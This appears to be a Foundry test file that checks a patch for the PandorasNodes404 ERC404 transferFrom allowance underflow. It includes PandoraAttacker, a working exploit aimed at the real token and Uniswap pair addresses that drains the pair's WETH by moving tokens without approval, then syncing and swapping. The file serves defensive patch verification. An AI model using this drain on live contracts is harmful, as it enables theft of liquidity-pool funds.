// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the PandorasNodes404 (ERC404) transferFrom allowance underflow (Feb 2024).
//
// The fix (patch/fix.diff): the ERC20 branch of transferFrom() requires
// `allowed >= amountOrId` before `allowance[from][msg.sender] = allowed - amountOrId`.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings (0.7.6); it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-02-PANDORA_exp --match-path test/PANDORA_patch.sol -vv

interface IERC20Like {
    function balanceOf(address account) external view returns (uint256);
}

interface IPandora404 {
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function minted() external view returns (uint256);
    function approve(address spender, uint256 amountOrId) external returns (bool);
    function transferFrom(address from, address to, uint256 amountOrId) external;
}

interface IUniPairV2 {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IPandora404 constant PANDORA = IPandora404(0xddaDF1bf44363D07E750C20219C2347Ed7D826b9);
IUniPairV2 constant V2_PAIR = IUniPairV2(0x89CB997C36776D910Cfba8948Ce38613636CBc3c);

/// The attack from test/PANDORA_exp.sol::testExploit(), moved into its own contract
/// (the same code as the Playground's PANDORADrain) so it can run against both versions.
contract PandoraAttacker {
    function attack() external {
        uint256 pandora_balance = PANDORA.balanceOf(address(V2_PAIR));
        PANDORA.transferFrom(address(V2_PAIR), address(PANDORA), pandora_balance - 1);
        V2_PAIR.sync();
        (uint256 ethReserve, uint256 oldPANDORAReserve,) = V2_PAIR.getReserves();
        PANDORA.transferFrom(address(PANDORA), address(V2_PAIR), pandora_balance - 1);
        uint256 newPANDORAReserve = PANDORA.balanceOf(address(V2_PAIR));
        uint256 amountin = newPANDORAReserve - oldPANDORAReserve;
        uint256 swapAmount = amountin * 9975 * ethReserve / (oldPANDORAReserve * 10_000 + amountin * 9975);
        V2_PAIR.swap(swapAmount, 0, address(this), "");
    }
}

contract PandoraPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xddadf1bf44363d07e750c20219c2347ed7d826b9.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_184_577);
        vm.label(address(PANDORA), "PandorasNodes404");
        vm.label(address(V2_PAIR), "BLOCK/WETH pair");
        vm.label(address(WETH), "WETH");
    }

    function _applyPatch() internal {
        vm.etch(address(PANDORA), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token lets the attacker drain the pair's WETH.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWethBefore = WETH.balanceOf(address(V2_PAIR));
        PandoraAttacker attacker = new PandoraAttacker();
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(V2_PAIR)), 18);
        assertEq(WETH.balanceOf(address(attacker)), pairWethBefore - 1, "pair drained to 1 wei");
        assertGt(pairWethBefore, 7.5 ether);
    }

    /// The patched token: the first unauthorized transferFrom reverts; the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(V2_PAIR));
        uint256 pairBlockBefore = PANDORA.balanceOf(address(V2_PAIR));
        (uint112 r0Before, uint112 r1Before,) = V2_PAIR.getReserves();

        PandoraAttacker attacker = new PandoraAttacker();
        vm.expectRevert(bytes("insufficient allowance"));
        attacker.attack();

        (uint112 r0After, uint112 r1After,) = V2_PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WETH", WETH.balanceOf(address(V2_PAIR)), 18);
        emit log_named_decimal_uint("patched: pair BLOCK", PANDORA.balanceOf(address(V2_PAIR)), 18);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(WETH.balanceOf(address(V2_PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(PANDORA.balanceOf(address(V2_PAIR)), pairBlockBefore, "pair keeps its BLOCK");
        assertEq(r0After, r0Before);
        assertEq(r1After, r1Before);
        assertEq(PANDORA.allowance(address(V2_PAIR), address(attacker)), 0, "no wrapped allowance");
    }

    /// The patch keeps approved transfers working: an approved spender can move up to its
    /// allowance, the allowance is spent, and one unit more than the rest reverts.
    function test_patched_approvedTransferFromStillWorks() public {
        _applyPatch();
        address spender = makeAddr("spender");
        address recipient = makeAddr("recipient");
        uint256 amount = 10 ether; // 10 BLOCK, far above `minted`, so the ERC20 branch
        assertGt(amount, PANDORA.minted());

        vm.prank(address(V2_PAIR));
        PANDORA.approve(spender, 15 ether);

        uint256 pairBefore = PANDORA.balanceOf(address(V2_PAIR));
        vm.prank(spender);
        PANDORA.transferFrom(address(V2_PAIR), recipient, amount);

        assertEq(PANDORA.balanceOf(recipient), amount, "recipient credited");
        assertEq(PANDORA.balanceOf(address(V2_PAIR)), pairBefore - amount, "owner debited");
        assertEq(PANDORA.allowance(address(V2_PAIR), spender), 5 ether, "allowance spent");

        // 6 BLOCK > the remaining 5 BLOCK allowance
        vm.prank(spender);
        vm.expectRevert(bytes("insufficient allowance"));
        PANDORA.transferFrom(address(V2_PAIR), recipient, 6 ether);

        // an unlimited approval is still not decremented
        vm.prank(address(V2_PAIR));
        PANDORA.approve(spender, type(uint256).max);
        vm.prank(spender);
        PANDORA.transferFrom(address(V2_PAIR), recipient, 5 ether);
        assertEq(PANDORA.allowance(address(V2_PAIR), spender), type(uint256).max, "max allowance kept");
        assertEq(PANDORA.balanceOf(recipient), 15 ether);
    }
}
